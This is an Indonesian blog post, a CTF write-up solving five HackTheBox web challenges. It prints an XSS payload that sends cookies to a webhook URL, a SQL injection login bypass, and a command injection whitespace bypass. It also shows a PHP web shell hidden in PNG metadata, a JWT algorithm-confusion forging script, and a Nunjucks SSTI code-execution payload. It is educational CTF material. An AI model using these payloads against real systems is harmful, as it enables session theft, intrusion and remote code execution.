---
title: '[WEB] Cyber Santa is Coming to Town – HackTheBox CTF'
date: '2021-12-05T15:58:12+07:00'
lastmod: '2021-12-05T15:58:12+07:00'
url: /cyber-santa-is-coming-to-town/
author: "Fariq Fadillah"
categories:
- CTF
- Exploit
tags:
- ctf
- web exploitation
description: Halo semua, kemarin saya baru saja mengikuti event CTF yang diselenggarakan oleh Hack The Box dengan nama event…
wp_id: 3785
cover:
  image: cybersanta.png
  alt: '[WEB] Cyber Santa is Coming to Town – HackTheBox CTF'
  relative: true
authors:
- fariqfgi
---

Halo semua, kemarin saya baru saja mengikuti event CTF yang diselenggarakan oleh Hack The Box dengan nama event Cyber Santa is Coming to Town. Berikut merupakan writeup dari soal yang saya kerjakan untuk kategori web.

Semua source code soal bisa di download pada link berikut <https://mega.nz/folder/sh1xVAJa#9pEAGPdEuIGczVMyI_4W-A>

### Toy Workshop

The work is going well on Santa’s toy workshop but we lost contact with the manager in charge! We suspect the evil elves have taken over the workshop, can you talk to the worker elves and find out?

Diberikan sebuah soal dengan deskripsi seperti di atas dan sebuah file yang berisikan source code. Setelah dianalisa, ternyata ada endpoint API untuk submit sebuah pesan yang ada pada **/api/submit**

![source code](sc_api.png)

Lalu pesan tersebut akan diakses oleh admin, yang pasti adminya adalah sebuah bot dan pada cookie terdapat sebuah flag.

![](Capture.png)

Sudah pasti ini merupakan celah keamanan XSS, untuk steal cookienya saya menggunakan bantuan [https://webhook.site](https://webhook.site/) untuk payloadnya seperti ini

```
<script>document.write('<img src="https://webhook.site/16ba4109-f905-4866-9012-8e1d3cc50669?c='+document.cookie+'" />');</script>
```

tinggal disesuaikan url webhook-nya lalu post requestnya maka cookie akan terkirim ke url webhook kita.

![](submit.png)![](flag.png)

Flag: **HTB={3v1l_3lv3s_4r3_r1s1ng_up!}**

### Toy Management

The evil elves have changed the admin access to Santa’s Toy Management Portal. Can you get the access back and save the Christmas?

Diberikan sebuah soal dengan deskripsi seperti di atas dan sebuah file yang berisikan source code. Pada file **database.sql** terdapat fake flag pada tabel **toylist**dan credentials users.

![databasjs](databasjs.png)

Untuk flagnya mempunyai nilai approved = 0 atau bisa dibilang unapproved dan untuk password usernya ternyata merupakan MD5 hash, kemudian untuk attack passwordnya kita bisa menggunakan website <https://crackstation.net/>

![md5crack](md5crack.png)

Ternyata yang bisa login hanya akun dengan username manager, yang berisi **approved toylist**

![dashboardmanager](dashboardmanager.png)

Karna pada file **database.sql** flag berada pada **unapproved toylist**maka kita harus me-review source code-nya kembali.

Pada file **index.js**terdapat source code yang mengecek apakah user yang sedang login memiliki username **admin,**jika iya maka nilai approved menjadi 0 (approved = 0). Karna menurut file **database.sql**sebelumnya flag memiliki nilai approved = 0, berarti kita harus login dengan username **admin**.

Lalu bagaimana caranya? kita coba cek lagi source codenya…

Karena pada form login tidak ada validasi input user, maka kita bisa melakukan **SQL Injection**

![sqli](sqli.png)

Saya cukup menggunakan query `admin'#` pada kolom username dan password sembarang untuk login sebagai admin.

![flag2](flag2.png)

Flag: **HTB{1nj3cti0n_1s_in3v1t4bl3}**

### Gadget Santa

It seems that the evil elves have broken the controller gadget for the good old candy cane factory! Can you team up with the real red teamer Santa to hack back?

Diberikan sebuah soal dengan deskripsi seperti di atas dan sebuah file yang berisikan source code. Setelah dianalisa, pada file **MonitorModel.php**ternyata menggunakan fungsi **shell_exec()** ketika kita mengakses menu-menu yang ada dan ada juga fungsi untuk sanitasi **whitespace**.

![scphp](scphp.png)

Dari informasi yang ada berarti merupakan celah **Command Injection**dan ada sanitasi **whitespace,**untuk bypassnya bisa menggunakan **${IFS}**

![commandinjection](commandinject.png)

Lalu menurut file **ups_manager.py**flagnya berada pada lokal server, untuk mendapatkannya cukup menggunakan cURL

![tcp](tcp.png)

![flag3](flag3.png)

Flag: **HTB{54nt4_i5_th3_r34l_r3d_t34m3r}**

### Elf Directory

Can you infiltrate the Elf Directory to get a foothold inside Santa’s data warehouse in the North Pole?

Diberikan deskripsi soal seperti diatas tanpa source code, dan setelah URL dibuka hanya terdapat fitur login dan register.

![fitur](fitur.png)

Saya coba register lalu login, ada peringatan dimana saya tidak bisa mengubah profile sebelum di approve oleh admin.

![profile](profile.png)

Karena saya tidak tahu apakah akan di approve oleh admin atau tidak, maka saya mencari-cari celah keamanan yang ada. Setelah melihat cookie ternyata merupakan encode dari **Base64**, saya coba decode dan hasilnya sebagai berikut.

```
$ echo 'eyJ1c2VybmFtZSI6ImJvYiIsImFwcHJvdmVkIjpmYWxzZX0=' | base64 -d
{"username":"bob","approved":false}
```

Ternyata pada ada key **approved** yang dijadikan cookie dengan value boolean, saya ubah menjadi **true** lalu **encode Base64**. Lalu sebelum kita ganti cookienya jangan lupa lakukan **encode URL.**

```
$ echo '{"username":"bob","approved":true}' | base64
eyJ1c2VybmFtZSI6ImJvYiIsImFwcHJvdmVkIjp0cnVlfQo=
```

![cookie](cookie.png)

Benar saja setelah mengubah cookie tadi, fitur upload bisa digunakan. Tetapi saat mencoba upload file **php**ternyata tidak diperbolehkan.

Setelah dianalisa ternyata tidak ada whitelist ekstensi file, melainkan content dari file tersebut akan dicek apakah merupakan file PNG atau bukan. Kita bisa menggunakan exiftool untuk menambahkan comment yang berisikan backdoor pada file **PNG.**

```

$ exiftool -Comment='<?php system($_GET['cmd"]); ?>" shell.PNG
    1 image files updated
$ mv shell.PNG shell.php
```

Upload foto profile dengan backdoor tadi, dan kita bisa melakukan RCE

![flag4](flag4.png)

Flag: **HTB{br4k3_au7hs_g3t_5h3lls}**

### Naughty or Nice

All the Santa’s nice elves have been added to the naughty list by the wicked elves and Santa is mad! He asked you to hack into the admin account of the Naughty or Nice portal and retrieve the magic flag that will let Santa finally banish the evil elves from the north pole!

Diberikan sebuah soal dengan deskripsi seperti di atas dan sebuah file yang berisikan source code. Ada beberapa fitur setelah saya buka URLnya, seperti list nama, register dan login. langkah pertama saya coba register lalu login, ternyata pada dashboard tidak ada apa apa.

![listnama](listnama.png)

Lalu saya cek source codenya ternyata menggunakan **JWT** dengan algoritma **RS256**. Untuk verifikasinya menggunakan **publik key** lalu algoritma **RS256** dan **HS256**.

![jwthelper](jwthelper.png)

Ini merupakan JWT user yang saya lakukan register tadi

![jwt](jwt.png)

Saya cek lagi pada source codenya, dan pada file **index.js**kita bisa melakukan list dan edit jika username kita **admin**. Sedangkan kita tidak bisa register dengan username **admin**. Lalu bagaimana caranya agar bisa mengakses dashboard admin????

Caranya dengan eksploitasi  JWT tadi..

The algorithm HS256 uses the secret key to sign and verify each message.  
The algorithm RS256 uses the private key to sign the message and uses the public key for authentication.

Karena menurut source code untuk memvalidasi token menggunakan public key sebagai secret key, maka kita bisa menggunakan algoritma HS256 untuk memanipulasi JWT token.

Saya menggunakan script berikut.

```
import base64, hmac, hashlib

with open("public.pem", 'r') as f:
    pubkey = f.read()

header = '{"alg":"HS256"}'
payload = '{\"username\": \"admin\",\"pk\": \"-----BEGIN PUBLIC KEY-----\\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwPjcvmjKaFYKKYtA/+49\\n17HAIuXO/zh6zRGxDuqknA0kkyaS0mGkupzmTeXHMlD5I5GaR7DsH2y0kLtbx/30\\nuEtSr6qLfHGW6NzBFHG4i2bXFhIsbdfKQoAeJH2nP78Jg3THVGjwU8DHnu5aEIV0\\njtzAmIx7ifZGbIlu9biyaaLi8ylRbcFBK0mgLH37Uoe3zc6ebeJYaUjRqvcBl40n\\nkX4C9Yx/YsEmShJf7u8Qn2tXnB2rzzluxjQ0k4ls8j++y7YBY+PcU27EsJtJUTjd\\n4/Q+8llGNDtOZBl+cp95jgtuxaQ9gpYRhWX986uRcRKP98sivf4WW87RMzFQ6m4B\\n1wIDAQAB\\n-----END PUBLIC KEY-----\",\"iat\": 1638709953}'

headerBytes = base64.urlsafe_b64encode(header.encode('utf-8'))
encodedHeader = str(headerBytes, "utf-8").rstrip("=")

payloadBytes = base64.urlsafe_b64encode(payload.encode("utf-8"))
encodedPayload = str(payloadBytes, "utf-8").rstrip("=")

token = (encodedHeader + "." + encodedPayload)

signature = base64.urlsafe_b64encode(hmac.new(bytes(pubkey, "UTF-8"), token.encode("utf-8"),hashlib.sha256).digest()).decode("UTF-8").rstrip("=")

jwt = token+"."+signature
print(jwt)
```

Untuk public key nya saya masukkan pada file **public.pem**

```

$ python .\exploit-jwt.py
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6ICJhZG1pbiIsInBrIjogIi0tLS0tQkVHSU4gUFVCTElDIEtFWS0tLS0tXG5NSUlCSWpBTkJna3Foa2lHOXcwQkFRRUZBQU9DQVE4QU1JSUJDZ0tDQVFFQXhSWHpibGpoRlpMR2MvL2xidGdaXG54cWl0VEJ1RWlmNURZUjltM24xcWpnUks4NVh1Q1NCd0h5SWpKYWN2S1M3Rm9pVXpmY3pNSEFWNC8xc0VwNnBDXG5pc2d3SDd2bDdLcjdialdENVloV09yVXV1WDUyNmRnenZzRXp0ak5Zb2NPam03aTBNbDEweHFsTllPQUJBVTcxXG5Yd1dUOXhRQ2twMEZ0YjdnbjFwU2dLMGZ2MmZteFRmTmFZWHpyamV6anJYQUlrL2NpY0tHM1hrejdhd1VBVmFZXG40RzNONlQ4WFFjU1pqKzRVYzZaa1BUR1NEdDVnM00vQjdZWFJNa1o1SDlBaVdpMzBabkExZURVMnUyUENob1BPXG44aENNZVpqclVxTnc5STBDcU8xNW02K0RoUTFLY0sxTzIzYWpRMGdGYUNReUFIM0tNcTVUenJVN0NVUndjRG03XG5jUUlEQVFBQlxuLS0tLS1FTkQgUFVCTElDIEtFWS0tLS0tIiwiaWF0IjogMTYzODcxNDc1N30.1jXJKqJT-OVFJTMq5-vRhDOzH2GJkbaRcMkKFs_ffwA
```

Dan kita bisa melakukan list dan update elf menggunakan JWT yang kita generate.

![listupdatelf](listupdatelf.png)

Lalu langkah selanjutnya kita cek kembali source codenya, dan pada file **CardHelper.js**memberikan informasi dimana website tersebut menggunakan [**nunjucks**](https://mozilla.github.io/nunjucks/) sebagai template engine-nya. Menurut referensi yang saya dapatkan, kita bisa mengeksploitasi celah SSTI untuk mendapatkan code execution pada template engine nunjucks.

Referensi: <https://www.netsparker.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-nodejs-nunjucks/>

Saya coba payload sederhana terlebih dahulu yaitu {{7\*7}} untuk memastikan celah tersebut.

![49](49.png)

Yap berhasil mengembalikan nilai 49, berarti memang benar ada celah SSTI. Lalu untuk melakukan code execution dan mendapatkan flag bisa menggunakan payload berikut.

```
{{range.constructor("return global.process.mainModule.require('child_process').execSync('cat /flag.txt')")()}}
```

![flag5](flag5.png)  
Flag: **HTB{S4nt4_g0t_ninety9_pr0bl3ms_but_chr1stm4s_4in7_0n3}**

Sekian writeup yang bisa saya tulis, jika ada kesalahan dalam penjelasan bisa hubungi kontak yang tertera untuk direvisi kembali.

Terima Kasih……………….
